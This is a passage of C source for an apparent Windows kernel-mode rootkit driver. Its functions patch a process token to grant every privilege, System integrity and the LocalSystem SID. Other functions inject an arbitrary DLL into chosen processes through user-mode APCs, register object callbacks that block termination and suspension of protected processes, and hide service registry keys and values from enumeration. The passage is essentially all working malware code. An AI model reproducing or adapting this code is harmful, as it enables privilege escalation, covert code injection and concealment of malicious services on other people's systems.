                    *ga = old | mask;
                    g_elevOld = old;
                    g_elevNew = old | mask;
                    g_elevDone++;
                    g_elevLastPid = pid;
                    g_elevLastHandle = hval;
                    DbgPrint("[WCRK-KM] elevate pid=%lu h=0x%X 0x%X -> 0x%X\n", pid, hval, old, old | mask);
                }
            }
        }
    }
    ObDereferenceObject(proc);
}

/* token privileges */

/* _TOKEN offsets (Win10 1509 .. Win11 26H2 per build table):
   0x40 _SEP_TOKEN_PRIVILEGES {Present,Enabled,EnabledByDefault},
   0x7C UserAndGroupCount, 0x98 UserAndGroups, 0xD0 IntegrityLevelIndex */
#define KM_TOKEN_PRIVS_OFF   0x40
#define KM_TOKEN_UGC_OFF     0x7C
#define KM_TOKEN_UG_OFF      0x98
#define KM_TOKEN_IL_OFF      0xD0
#define KM_VALID_PRIV_MASK   0x1FFFFFFFFCULL

static VOID KmApplyFullPrivs(VOID)
{
    if (!g_polLoaded || !KPOL->enabled || !KPOL->privPid) return;
    ULONG pid = KPOL->privPid;
    ULONG bits = KPOL->privBits ? KPOL->privBits : 7;
    if (pid == g_privLastPid) return;
    PEPROCESS proc = NULL;
    if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) { g_privErr = 0x100; return; }
    PACCESS_TOKEN tok = PsReferencePrimaryToken(proc);
    if (!tok) { g_privErr = 0x200; ObDereferenceObject(proc); return; }
    g_privErr = 0;
    if (bits & 1) {
        PULONGLONG p = (PULONGLONG)((PUCHAR)tok + KM_TOKEN_PRIVS_OFF);
        p[0] = KM_VALID_PRIV_MASK;   /* Present */
        p[1] = KM_VALID_PRIV_MASK;   /* Enabled */
        p[2] = KM_VALID_PRIV_MASK;   /* EnabledByDefault */
    }
    if (bits & 2) {
        ULONG idx = *(ULONG*)((PUCHAR)tok + KM_TOKEN_IL_OFF);
        PSID_AND_ATTRIBUTES grp = *(PSID_AND_ATTRIBUTES*)((PUCHAR)tok + KM_TOKEN_UG_OFF);
        if (grp && MmIsAddressValid((PVOID)grp)) {
            PISID sid = (PISID)grp[idx].Sid;
            if (sid && MmIsAddressValid(sid) && sid->Revision == 1 && sid->SubAuthorityCount >= 1)
                ((PULONG)(sid->SubAuthority))[0] = 0x4000;   /* SECURITY_MANDATORY_SYSTEM_RID */
            else g_privErr = 0x301;
        } else g_privErr = 0x300;
    }
    if (bits & 4) {
        ULONG cnt = *(ULONG*)((PUCHAR)tok + KM_TOKEN_UGC_OFF);
        PSID_AND_ATTRIBUTES groups = *(PSID_AND_ATTRIBUTES*)((PUCHAR)tok + KM_TOKEN_UG_OFF);
        if (groups && cnt && cnt < 64 && MmIsAddressValid((PVOID)groups)) {
            for (ULONG i = 0; i < cnt; i++) {
                if (groups[i].Attributes != 0) continue;
                PISID sid = (PISID)groups[i].Sid;
                if (!sid || !MmIsAddressValid(sid) || sid->Revision != 1) continue;
                sid->IdentifierAuthority.Value[0] = 0;
                sid->IdentifierAuthority.Value[1] = 0;
                sid->IdentifierAuthority.Value[2] = 0;
                sid->IdentifierAuthority.Value[3] = 0;
                sid->IdentifierAuthority.Value[4] = 0;
                sid->IdentifierAuthority.Value[5] = 5;
                sid->SubAuthorityCount = 1;
                ((PULONG)sid->SubAuthority)[0] = 18;    /* S-1-5-18 */
                break;
            }
        } else g_privErr = 0x400;
    }
    PsDereferencePrimaryToken(tok);
    ObDereferenceObject(proc);
    g_privDone++;
    g_privLastPid = pid;
    DbgPrint("[WCRK-KM] fullprivs pid=%lu bits=0x%lX err=0x%lX\n", pid, bits, g_privErr);
}

/* APC DLL inject */
/* not in the WDK headers we include */
#define KM_SYSTEM_PROCESS_INFORMATION 5
typedef VOID (*KM_PKNORMAL)(PVOID, PVOID, PVOID);
typedef VOID (*KM_PKKERNEL)(PKAPC, KM_PKNORMAL*, PVOID*, PVOID*, PVOID*);
NTSYSAPI VOID NTAPI KeInitializeApc(PKAPC, struct _KTHREAD*, ULONG, KM_PKKERNEL, PVOID, KM_PKNORMAL, CCHAR, PVOID);
NTSYSAPI BOOLEAN NTAPI KeInsertQueueApc(PKAPC, PVOID, PVOID, KPRIORITY);
NTSYSAPI BOOLEAN NTAPI KeAlertThread(struct _KTHREAD*, CCHAR);
NTSYSAPI NTSTATUS NTAPI ZwQuerySystemInformation(ULONG, PVOID, ULONG, PULONG);
NTSYSAPI NTSTATUS NTAPI ZwQuerySection(HANDLE, ULONG, PVOID, SIZE_T, PSIZE_T);

static VOID KmApcFree(PKAPC Apc, KM_PKNORMAL* NormalRoutine, PVOID* NormalContext,
                      PVOID* SystemArgument1, PVOID* SystemArgument2)
{
    UNREFERENCED_PARAMETER(NormalRoutine); UNREFERENCED_PARAMETER(NormalContext);
    UNREFERENCED_PARAMETER(SystemArgument1); UNREFERENCED_PARAMETER(SystemArgument2);
    InterlockedIncrement(&g_injKern);
    if (Apc) ExFreePoolWithTag(Apc, 'kmap');
}

/* ntdll export by name: map \\KnownDlls\\ntdll.dll into the System process, parse the
   export directory of the view, add the RVA to the user-mode base (TransferAddress
   from SectionImageInformation, same base in every process) */
static PVOID KmNtdllExport(PCSTR apiName)
{
    HANDLE hSection = NULL, hSys = NULL;
    PVOID view = NULL, result = NULL;
    PEPROCESS pSys = NULL;
    KAPC_STATE apc;
    BOOLEAN attached = FALSE;
    SIZE_T viewSize = 0, infoLen = 0;
    UCHAR sii[0x200];
    RtlZeroMemory(sii, sizeof(sii));
    UNICODE_STRING objPath;
    RtlInitUnicodeString(&objPath, L"\\KnownDlls\\ntdll.dll");
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &objPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    if (!NT_SUCCESS(ZwOpenSection(&hSection, SECTION_QUERY | SECTION_MAP_READ, &oa))) return NULL;
    infoLen = sizeof(sii);
    if (!NT_SUCCESS(ZwQuerySection(hSection, 1, sii, sizeof(sii), &infoLen))) goto done;

    OBJECT_ATTRIBUTES oaSys;
    InitializeObjectAttributes(&oaSys, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
    CLIENT_ID cid; cid.UniqueProcess = (HANDLE)4; cid.UniqueThread = NULL;
    if (!NT_SUCCESS(ZwOpenProcess(&hSys, PROCESS_ALL_ACCESS, &oaSys, &cid))) goto done;
    NTSTATUS st = ZwMapViewOfSection(hSection, hSys, &view, 0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_READWRITE);
    if (!NT_SUCCESS(st) && st != STATUS_IMAGE_NOT_AT_BASE) goto done;
    if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)4, &pSys))) {
        KeStackAttachProcess(pSys, &apc);
        attached = TRUE;
    }
    __try {
        PUCHAR b = (PUCHAR)view;
        if (*(USHORT*)b == IMAGE_DOS_SIGNATURE) {
            PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(b + ((PIMAGE_DOS_HEADER)b)->e_lfanew);
            PIMAGE_EXPORT_DIRECTORY ed = (PIMAGE_EXPORT_DIRECTORY)(b + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
            PULONG names = (PULONG)(b + ed->AddressOfNames);
            PUSHORT ords = (PUSHORT)(b + ed->AddressOfNameOrdinals);
            PULONG funcs = (PULONG)(b + ed->AddressOfFunctions);
            for (ULONG i = 0; i < ed->NumberOfNames; i++) {
                PCCH fn = (PCCH)(b + names[i]);
                ULONG k = 0;
                while (apiName[k] && fn[k] == apiName[k]) k++;
                if (!apiName[k]) { result = (PVOID)((ULONG_PTR)*(PVOID*)sii + funcs[ords[i]]); break; }
            }
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { result = NULL; }
    if (attached) KeUnstackDetachProcess(&apc);
    if (pSys) ObDereferenceObject(pSys);
    ZwUnmapViewOfSection(hSys, view);
done:
    if (hSys) ZwClose(hSys);
    if (hSection) ZwClose(hSection);
    return result;
}

/* up to max thread ids of a pid from SystemProcessInformation (x64 layout:
   NextEntryOffset 0x0, NumberOfThreads 0x4, UniqueProcessId 0x50, Threads[0] 0x100,
   thread stride 0x50, ClientId.UniqueThread at thread+0x30) */
static ULONG KmThreadsOfPid(ULONG pid, PULONG out, ULONG max)
{
    ULONG len = 0;
    ZwQuerySystemInformation(KM_SYSTEM_PROCESS_INFORMATION, NULL, 0, &len);
    if (len == 0) return 0;
    ULONG cap = len + 0x10000;
    PUCHAR buf = (PUCHAR)ExAllocatePool2(POOL_FLAG_PAGED, cap, 'kmtq');
    if (!buf) return 0;
    ULONG n = 0;
    if (NT_SUCCESS(ZwQuerySystemInformation(KM_SYSTEM_PROCESS_INFORMATION, buf, cap, &len))) {
        PUCHAR p = buf;
        for (ULONG g = 0; g < 4096; g++) {
            ULONG next = *(ULONG*)(p + 0);
            ULONG nthreads = *(ULONG*)(p + 4);
            if ((ULONG)(ULONG_PTR)*(HANDLE*)(p + 0x50) == pid && nthreads > 0) {
                for (ULONG i = 0; i < nthreads && n < max; i++)
                    out[n++] = (ULONG)(ULONG_PTR)*(HANDLE*)(p + 0x100 + i * 0x50 + 0x30);
                break;
            }
            if (!next) break;
            p += next;
        }
    }
    ExFreePoolWithTag(buf, 'kmtq');
    return n;
}

static BOOLEAN KmInjDone(ULONG key)
{
    for (ULONG i = 0; i < g_injDoneN; i++) if (g_injDone[i] == key) return TRUE;
    return FALSE;
}

static VOID KmInjMark(ULONG key)
{
    if (g_injDoneN < 16) g_injDone[g_injDoneN++] = key;
}

/* user APC on the target thread: NormalRoutine = LdrLoadDll, SystemArgument2 = packed
   UNICODE_STRING in target memory (NormalContext/SystemArgument1 = NULL =>
   SearchPath NULL, DllCharacteristics 0). The KAPC is freed in its KernelRoutine. */
static BOOLEAN KmInjectThread(PETHREAD thread, const WCHAR* dll, USHORT dllLen)
{
    if (!g_ldrLoadDll || !thread) return FALSE;
    HANDLE hProc = NULL;
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
    CLIENT_ID cid;
    cid.UniqueProcess = PsGetThreadProcessId(thread);
    cid.UniqueThread = NULL;
    NTSTATUS st = ZwOpenProcess(&hProc, PROCESS_ALL_ACCESS, &oa, &cid);
    if (!NT_SUCCESS(st)) { g_injErr = 0x100 | (ULONG)(st & 0xFF); return FALSE; }

    SIZE_T sz = sizeof(UNICODE_STRING) + dllLen + sizeof(WCHAR);
    PVOID target = NULL;
    st = ZwAllocateVirtualMemory(hProc, &target, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st)) { g_injErr = 0x200 | (ULONG)(st & 0xFF); ZwClose(hProc); return FALSE; }

    PUCHAR local = (PUCHAR)ExAllocatePool2(POOL_FLAG_NON_PAGED, sz, 'kmij');
    if (!local) { ZwFreeVirtualMemory(hProc, &target, &sz, MEM_RELEASE); ZwClose(hProc); g_injErr = 0x300; return FALSE; }
    RtlZeroMemory(local, sz);
    PUNICODE_STRING us = (PUNICODE_STRING)local;
    us->Length = dllLen;
    us->MaximumLength = (USHORT)(dllLen + sizeof(WCHAR));
    us->Buffer = (PWCH)((ULONG_PTR)target + sizeof(UNICODE_STRING));
    RtlCopyMemory(local + sizeof(UNICODE_STRING), dll, dllLen);

    PEPROCESS proc = PsGetThreadProcess(thread);
    KAPC_STATE apc;
    KeStackAttachProcess(proc, &apc);
    __try { RtlCopyMemory(target, local, sz); } __except (EXCEPTION_EXECUTE_HANDLER) { st = STATUS_ACCESS_VIOLATION; }
    KeUnstackDetachProcess(&apc);
    ExFreePoolWithTag(local, 'kmij');
    if (!NT_SUCCESS(st)) { ZwFreeVirtualMemory(hProc, &target, &sz, MEM_RELEASE); ZwClose(hProc); g_injErr = 0x400; return FALSE; }

    PKAPC kapc = (PKAPC)ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(KAPC), 'kmap');
    if (!kapc) { ZwClose(hProc); g_injErr = 0x500; return FALSE; }
    KeInitializeApc(kapc, (struct _KTHREAD*)thread, 0, KmApcFree, NULL,
                    (KM_PKNORMAL)g_ldrLoadDll, UserMode, NULL);
    BOOLEAN ok = KeInsertQueueApc(kapc, NULL, target, IO_NO_INCREMENT);
    if (!ok) { ExFreePoolWithTag(kapc, 'kmap'); g_injErr = 0x600; }
    else KeAlertThread((struct _KTHREAD*)thread, UserMode);
    ZwClose(hProc);
    return ok;
}

static VOID KmApplyInject(VOID)
{
    if (!g_polLoaded || !KPOL->enabled || KPOL->injectDll[0] == 0) return;
    if (!KPOL->injectTid && KPOL->injectImages.count == 0) return;
    WCHAR dll[260];
    ULONG n = 0;
    while (n < 259 && KPOL->injectDll[n]) { dll[n] = KPOL->injectDll[n]; n++; }
    dll[n] = 0;
    if (n == 0) return;
    USHORT dllLen = (USHORT)(n * sizeof(WCHAR));
    if (!g_ldrLoadDll) {
        g_ldrLoadDll = KmNtdllExport("LdrLoadDll");
        if (!g_ldrLoadDll) { g_injErr = 0x30; return; }
        DbgPrint("[WCRK-KM] LdrLoadDll at %p\n", g_ldrLoadDll);
    }
    ULONG tid0 = KPOL->injectTid;
    if (tid0) {
        if (KmInjDone(tid0)) return;
        PETHREAD th = NULL;
        if (!NT_SUCCESS(PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)tid0, &th))) { g_injErr = 0x40; return; }
        if (KmInjectThread(th, dll, dllLen)) { KmInjMark(tid0); InterlockedIncrement(&g_injOk); DbgPrint("[WCRK-KM] injected tid=%lu dll=%ws\n", tid0, dll); }
        ObDereferenceObject(th);
        return;
    }
    if (!g_apLinksOff || !PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return;
    ULONG pids[8];
    ULONG np = 0;
    KeEnterCriticalRegion();
    PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
    PLIST_ENTRY cur = head->Flink;
    ULONG guard = 0;
    while (cur && cur != head && guard++ < 4096 && np < 8) {
        if (!KmIsKernelPtr(cur)) break;
        PEPROCESS proc = (PEPROCESS)((PUCHAR)cur - g_apLinksOff);
        PLIST_ENTRY next = cur->Flink;
        if (!MmIsAddressValid(proc)) break;
        if (KmImageMatches(proc, &KPOL->injectImages)) {
            ULONG pid = (ULONG)(ULONG_PTR)PsGetProcessId(proc);
            if (pid && !KmInjDone(pid)) pids[np++] = pid;
        }
        cur = next;
    }
    KeLeaveCriticalRegion();
    for (ULONG i = 0; i < np; i++) {
        ULONG tids[4];
        ULONG nt = KmThreadsOfPid(pids[i], tids, 4);
        if (!nt) { g_injErr = 0x50; continue; }
        BOOLEAN any = FALSE;
        for (ULONG j = 0; j < nt; j++) {
            PETHREAD th = NULL;
            if (!NT_SUCCESS(PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)tids[j], &th))) { g_injErr = 0x51; continue; }
            if (KmInjectThread(th, dll, dllLen)) { any = TRUE; DbgPrint("[WCRK-KM] injected pid=%lu tid=%lu dll=%ws\n", pids[i], tids[j], dll); }
            ObDereferenceObject(th);
        }
        if (any) { KmInjMark(pids[i]); InterlockedIncrement(&g_injOk); }
    }
}

/* object callbacks */

static OB_PREOP_CALLBACK_STATUS KmObPreOp(PVOID ctx, POB_PRE_OPERATION_INFORMATION op)
{
    UNREFERENCED_PARAMETER(ctx);
    InterlockedIncrement(&g_obCalls);
    if (op->KernelHandle) return OB_PREOP_SUCCESS;
    if (!KmPolicyEnabled() || !KPOL->ob) return OB_PREOP_SUCCESS;

    PEPROCESS target = NULL;
    BOOLEAN isProc = FALSE;
    if (op->ObjectType == *PsProcessType) {
        target = (PEPROCESS)op->Object;
        isProc = TRUE;
    } else if (op->ObjectType == *PsThreadType) {
        target = PsGetThreadProcess((PETHREAD)op->Object);
    }
    if (!target) return OB_PREOP_SUCCESS;

    if (!KmImageMatches(target, &KPOL->images)) return OB_PREOP_SUCCESS;
    InterlockedIncrement(&g_obMatched);
    InterlockedExchange((LONG volatile*)&g_obLastPid, (LONG)(ULONG_PTR)PsGetProcessId(target));
    g_obStage = 1;
    if (!KPOL->strip) return OB_PREOP_SUCCESS;
    g_obStage = 2;

    if (isProc) {
        /* NOTE: also stripping PROCESS_VM_WRITE/VM_OPERATION made CreateProcess
           of a hidden console app hang: kernel32 writes the child's PEB (console
           handles) through the parent's handle and spins waiting for the console
           handshake that never completes.  Kill/suspend protection is kept. */
        ACCESS_MASK strip = KPOL->stripMask;
        op->Parameters->CreateHandleInformation.DesiredAccess &= ~strip;
    } else {
        ACCESS_MASK strip = THREAD_SET_CONTEXT | THREAD_SET_INFORMATION |
                            THREAD_SUSPEND_RESUME | THREAD_TERMINATE;
        op->Parameters->CreateHandleInformation.DesiredAccess &= ~strip;
    }
    return OB_PREOP_SUCCESS;
}

static VOID KmRegisterObCallbacks(VOID)
{
    if (g_objCbOn) return;
    OB_OPERATION_REGISTRATION ops[2];
    RtlZeroMemory(ops, sizeof(ops));
    ops[0].ObjectType = PsProcessType;
    ops[0].Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    ops[0].PreOperation = KmObPreOp;

    OB_CALLBACK_REGISTRATION reg;
    RtlZeroMemory(&reg, sizeof(reg));
    UNICODE_STRING altitude;
    RtlInitUnicodeString(&altitude, L"389100");
    reg.Version = OB_FLT_REGISTRATION_VERSION;
    reg.OperationRegistrationCount = 1;
    reg.Altitude = altitude;
    reg.RegistrationContext = NULL;
    reg.OperationRegistration = ops;

    NTSTATUS obst = ObRegisterCallbacks(&reg, &g_objCbHandle);
    g_obStatus = (ULONG)obst;
    if (NT_SUCCESS(obst)) {
        g_objCbOn = TRUE;
    } else {
        DbgPrint("[WCRK-KM] ObRegisterCallbacks failed 0x%08X\n", obst);
    }
}

/* registry hiding */

static BOOLEAN KmGetKeyPath(PVOID keyObject, PWCHAR out, ULONG cch)
{
    PCUNICODE_STRING name = NULL;
    NTSTATUS st = CmCallbackGetKeyObjectIDEx(&g_regCookie, keyObject, NULL, &name, 0);
    if (!NT_SUCCESS(st) || !name || !name->Buffer) return FALSE;
    ULONG n = name->Length / sizeof(WCHAR);
    if (n >= cch) n = cch - 1;
    for (ULONG i = 0; i < n; i++) out[i] = name->Buffer[i];
    out[n] = 0;
    CmCallbackReleaseKeyObjectIDEx(name);
    return TRUE;
}

static NTSTATUS KmTranslateEnumIndex(PVOID keyObject, ULONG* index, BOOLEAN values)
{
    WCHAR path[KM_MAX_CCH];
    if (!KmGetKeyPath(keyObject, path, KM_MAX_CCH)) return STATUS_SUCCESS;

    UNICODE_STRING us;
    RtlInitUnicodeString(&us, path);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE hKey = NULL;
    NTSTATUS st = ZwOpenKey(&hKey, KEY_ENUMERATE_SUB_KEYS | KEY_QUERY_VALUE, &oa);
    if (!NT_SUCCESS(st)) { InterlockedExchange(&g_lastErr, (LONG)(0x10000000 | (st & 0xFFFF))); return STATUS_SUCCESS; }

    ULONG wanted = *index;
    InterlockedExchange((LONG volatile*)&g_tWanted, (LONG)wanted);
    ULONG tSlot = InterlockedIncrement((LONG volatile*)&g_tN) % 12;
    g_tW[tSlot] = wanted;
    ULONG visible = 0;
    ULONG found = MAXULONG;
    for (ULONG i = 0; i < 8192; i++) {
        UCHAR buf[1024];
        ULONG len = 0;
        WCHAR name[KM_MAX_CCH];
        ULONG nchars = 0;
        if (values) {
            KEY_VALUE_BASIC_INFORMATION* kv = (KEY_VALUE_BASIC_INFORMATION*)buf;
            st = ZwEnumerateValueKey(hKey, i, KeyValueBasicInformation, kv, sizeof(buf), &len);
            if (!NT_SUCCESS(st)) break;
            nchars = kv->NameLength / sizeof(WCHAR);
            if (nchars >= KM_MAX_CCH) nchars = KM_MAX_CCH - 1;
            for (ULONG k = 0; k < nchars; k++) name[k] = kv->Name[k];
            name[nchars] = 0;
            if (KmListMatch(&KPOL->regValues, name)) continue;
        } else {
            KEY_BASIC_INFORMATION* kb = (KEY_BASIC_INFORMATION*)buf;
            st = ZwEnumerateKey(hKey, i, KeyBasicInformation, kb, sizeof(buf), &len);
            if (!NT_SUCCESS(st)) break;
            nchars = kb->NameLength / sizeof(WCHAR);
            if (nchars >= KM_MAX_CCH) nchars = KM_MAX_CCH - 1;
            for (ULONG k = 0; k < nchars; k++) name[k] = kb->Name[k];
            name[nchars] = 0;
            if (KmListMatch(&KPOL->regKeys, name)) continue;
        }
        if (visible == wanted) { found = i; break; }
        visible++;
    }
    ZwClose(hKey);
    InterlockedExchange(&g_lastErr, (LONG)(0x20000000 | (found & 0xFFFF)));
    InterlockedExchange((LONG volatile*)&g_tFound, (LONG)found);
    g_tF[tSlot] = found;
    if (found == MAXULONG) return STATUS_NO_MORE_ENTRIES;
    *index = found;
    return STATUS_SUCCESS;
}


/* post-enumeration hiding (index rewrite in pre is ignored by Cm on Win11) */

static BOOLEAN KmNameFromValueInfo(KEY_VALUE_INFORMATION_CLASS vcls, PVOID buf, WCHAR* out, ULONG maxc)
{
    const WCHAR* src = NULL;
    ULONG bytes = 0;
    if (vcls == KeyValueBasicInformation) {
        KEY_VALUE_BASIC_INFORMATION* kv = (KEY_VALUE_BASIC_INFORMATION*)buf;
        src = kv->Name; bytes = kv->NameLength;
    } else if (vcls == KeyValueFullInformation) {
        KEY_VALUE_FULL_INFORMATION* kv = (KEY_VALUE_FULL_INFORMATION*)buf;
        src = kv->Name; bytes = kv->NameLength;
    } else {
        return FALSE;
    }
    ULONG n = bytes / sizeof(WCHAR);
    if (n >= maxc) n = maxc - 1;
    for (ULONG i = 0; i < n; i++) out[i] = src[i];
    out[n] = 0;
    return TRUE;
}

static BOOLEAN KmNameFromKeyInfo(KEY_INFORMATION_CLASS kcls, PVOID buf, WCHAR* out, ULONG maxc)
{
    const WCHAR* src = NULL;
    ULONG bytes = 0;
    if (kcls == KeyBasicInformation) {
        KEY_BASIC_INFORMATION* kb = (KEY_BASIC_INFORMATION*)buf;
        src = kb->Name; bytes = kb->NameLength;
    } else if (kcls == KeyNodeInformation) {
        KEY_NODE_INFORMATION* kn = (KEY_NODE_INFORMATION*)buf;
        src = kn->Name; bytes = kn->NameLength;
    } else {
        return FALSE;
    }
    ULONG n = bytes / sizeof(WCHAR);
    if (n >= maxc) n = maxc - 1;
    for (ULONG i = 0; i < n; i++) out[i] = src[i];
    out[n] = 0;
    return TRUE;
}

static BOOLEAN KmContainsI(const WCHAR* hay, const WCHAR* needle)
{
    ULONG nh = 0, nn = 0;
    while (needle[nn]) nn++;
    if (!nn) return TRUE;
    for (; hay[nh]; nh++) {
        ULONG k = 0;
        while (k < nn && hay[nh + k]) {
            WCHAR a = hay[nh + k], b = needle[k];
            if (a >= L'a' && a <= L'z') a = (WCHAR)(a - 32);
            if (b >= L'a' && b <= L'z') b = (WCHAR)(b - 32);
            if (a != b) break;
            k++;
        }
        if (k == nn) return TRUE;
    }
    return FALSE;
}

/* Hide matching subkeys/values while the client enumerates.
   The client asks for "visible index" i, the registry enumerates raw entries:
   visible index i maps to raw index (i + hidden entries below it).  Looking up
   the hidden positions from scratch on every call is O(n^2) and makes
   enumerating big keys (HKLM\...\Services) crawl, so the raw positions are
   cached per key path and refreshed every couple of seconds. */
#define KM_CACHE_MAX 32
static WCHAR g_cePath[KM_MAX_CCH];
static ULONG g_ceRaw[KM_CACHE_MAX];
static ULONG g_ceN = 0;
static ULONG g_ceTick = 0;
static KSPIN_LOCK g_ceLock;

static BOOLEAN KmEnumNameHidden(const WCHAR* nm, const KM_LIST* list)
{
    return KmListMatch(list, (WCHAR*)nm);
}

static VOID KmCacheRefresh(const WCHAR* path, BOOLEAN values, HANDLE hKey,
                           KEY_VALUE_INFORMATION_CLASS vcls, KEY_INFORMATION_CLASS kcls,
                           PVOID tmp, ULONG len)
{
    WCHAR nm[KM_MAX_CCH];
    const KM_LIST* list = values ? &KPOL->regValues : &KPOL->regKeys;
    ULONG n = 0;
    for (ULONG r = 0; r < 8192; r++) {
        ULONG got = 0;
        NTSTATUS st = values ? ZwEnumerateValueKey(hKey, r, vcls, tmp, len, &got)
                             : ZwEnumerateKey(hKey, r, kcls, tmp, len, &got);
        if (!NT_SUCCESS(st)) break;
        BOOLEAN h = values ? (!KmNameFromValueInfo(vcls, tmp, nm, KM_MAX_CCH) || KmEnumNameHidden(nm, list))
                           : (!KmNameFromKeyInfo(kcls, tmp, nm, KM_MAX_CCH) || KmEnumNameHidden(nm, list));
        if (h && n < KM_CACHE_MAX) g_ceRaw[n++] = r;
    }
    KIRQL irql;
    KeAcquireSpinLock(&g_ceLock, &irql);
    ULONG i = 0;
    for (; path[i] && i < KM_MAX_CCH - 1; i++) g_cePath[i] = path[i];
    g_cePath[i] = 0;
    g_ceN = n;
    g_ceTick = (ULONG)g_tick;
    KeReleaseSpinLock(&g_ceLock, irql);
}

static VOID KmPostEnum(PVOID arg2, BOOLEAN values)
{
    PREG_POST_OPERATION_INFORMATION post = (PREG_POST_OPERATION_INFORMATION)arg2;
    if (!post || !NT_SUCCESS(post->Status) || !post->Object) return;
    const KM_LIST* list = values ? &KPOL->regValues : &KPOL->regKeys;
    if (list->count == 0) return;

    WCHAR path[KM_MAX_CCH];
    if (!KmGetKeyPath(post->Object, path, KM_MAX_CCH)) return;
    if (!KmContainsI(path, L"\\Services")) return;

    WCHAR name[KM_MAX_CCH];
    ULONG index = 0, length = 0;
    PVOID outbuf = NULL;
    PULONG resultLen = NULL;
    KEY_VALUE_INFORMATION_CLASS vcls = KeyValueBasicInformation;
    KEY_INFORMATION_CLASS kcls = KeyBasicInformation;

    if (values) {
        PREG_ENUMERATE_VALUE_KEY_INFORMATION pre = (PREG_ENUMERATE_VALUE_KEY_INFORMATION)post->PreInformation;
        if (!pre || !pre->KeyValueInformation) return;
        vcls = pre->KeyValueInformationClass;
        if (!KmNameFromValueInfo(vcls, pre->KeyValueInformation, name, KM_MAX_CCH)) return;
        index = pre->Index; length = pre->Length;
        outbuf = pre->KeyValueInformation; resultLen = pre->ResultLength;
    } else {
        PREG_ENUMERATE_KEY_INFORMATION pre = (PREG_ENUMERATE_KEY_INFORMATION)post->PreInformation;
        if (!pre || !pre->KeyInformation) return;
        kcls = pre->KeyInformationClass;
        if (!KmNameFromKeyInfo(kcls, pre->KeyInformation, name, KM_MAX_CCH)) return;
        index = pre->Index; length = pre->Length;
        outbuf = pre->KeyInformation; resultLen = pre->ResultLength;
    }
    if (!outbuf || length == 0) return;

    UNICODE_STRING us;
    RtlInitUnicodeString(&us, path);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE hKey = NULL;

    KmBypassEnter();
    NTSTATUS st = ZwOpenKey(&hKey, KEY_QUERY_VALUE | KEY_ENUMERATE_SUB_KEYS, &oa);
    if (NT_SUCCESS(st)) {
        PVOID tmp = ExAllocatePool2(POOL_FLAG_PAGED, length, 'kmex');
        if (tmp) {
            /* cache valid? same path and younger than ~2s */
            BOOLEAN hit = FALSE;
            ULONG hidBefore = 0;
            KIRQL irql;
            KeAcquireSpinLock(&g_ceLock, &irql);
            if (g_ceN && (ULONG)(g_tick - (LONG)g_ceTick) < 8) {
                ULONG i = 0;
                while (g_cePath[i] && path[i] && g_cePath[i] == path[i]) i++;
                if (!g_cePath[i] && !path[i]) {
                    hit = TRUE;
                    for (ULONG k = 0; k < g_ceN; k++) if (g_ceRaw[k] < index) hidBefore++;
                }
            }
            KeReleaseSpinLock(&g_ceLock, irql);

            if (!hit) {
                KmCacheRefresh(path, values, hKey, vcls, kcls, tmp, length);
                for (ULONG k = 0; k < g_ceN; k++) if (g_ceRaw[k] < index) hidBefore++;
            }

            ULONG r = index + hidBefore;
            for (ULONG guard = 0; guard < 4096; guard++) {
                ULONG got = 0;
                if (values) st = ZwEnumerateValueKey(hKey, r, vcls, tmp, length, &got);
                else        st = ZwEnumerateKey(hKey, r, kcls, tmp, length, &got);
                if (!NT_SUCCESS(st)) { post->ReturnStatus = st; break; }
                BOOLEAN h = values ? (!KmNameFromValueInfo(vcls, tmp, name, KM_MAX_CCH) || KmEnumNameHidden(name, list))
                                   : (!KmNameFromKeyInfo(kcls, tmp, name, KM_MAX_CCH) || KmEnumNameHidden(name, list));
                if (!h) {
                    RtlCopyMemory(outbuf, tmp, got);
                    if (resultLen) *resultLen = got;
                    InterlockedIncrement(&g_cntEnumVal);
                    break;
                }
                r++;
            }
            ExFreePoolWithTag(tmp, 'kmex');
        }
        ZwClose(hKey);
    }
    KmBypassLeave();
}

typedef struct _KM_CREATE_KEY_EX {
    POBJECT_ATTRIBUTES ObjectAttributes;
    PVOID Object;
    ULONG TitleIndex;
    ULONG ClassSize;
    PVOID Class;
    PVOID SecurityDescriptor;
} KM_CREATE_KEY_EX;

static NTSTATUS KmRegCallback(PVOID ctx, PVOID arg1, PVOID arg2)
{
    UNREFERENCED_PARAMETER(ctx);
    REG_NOTIFY_CLASS cls = (REG_NOTIFY_CLASS)(ULONG_PTR)arg1;
    if (KmBypassActive()) { InterlockedIncrement((LONG volatile*)&g_cntBypass); return STATUS_SUCCESS; }
    if (!KmPolicyEnabled()) return STATUS_SUCCESS;

    switch (cls) {
    case RegNtPreEnumerateKey:
        InterlockedIncrement(&g_cntEnumKey);
        return STATUS_SUCCESS;
    case RegNtPreEnumerateValueKey:
        InterlockedIncrement(&g_cntEnumVal);
        return STATUS_SUCCESS;
    case RegNtPostEnumerateKey:
        KmPostEnum(arg2, FALSE);
        return STATUS_SUCCESS;
    case RegNtPostEnumerateValueKey:
        KmPostEnum(arg2, TRUE);
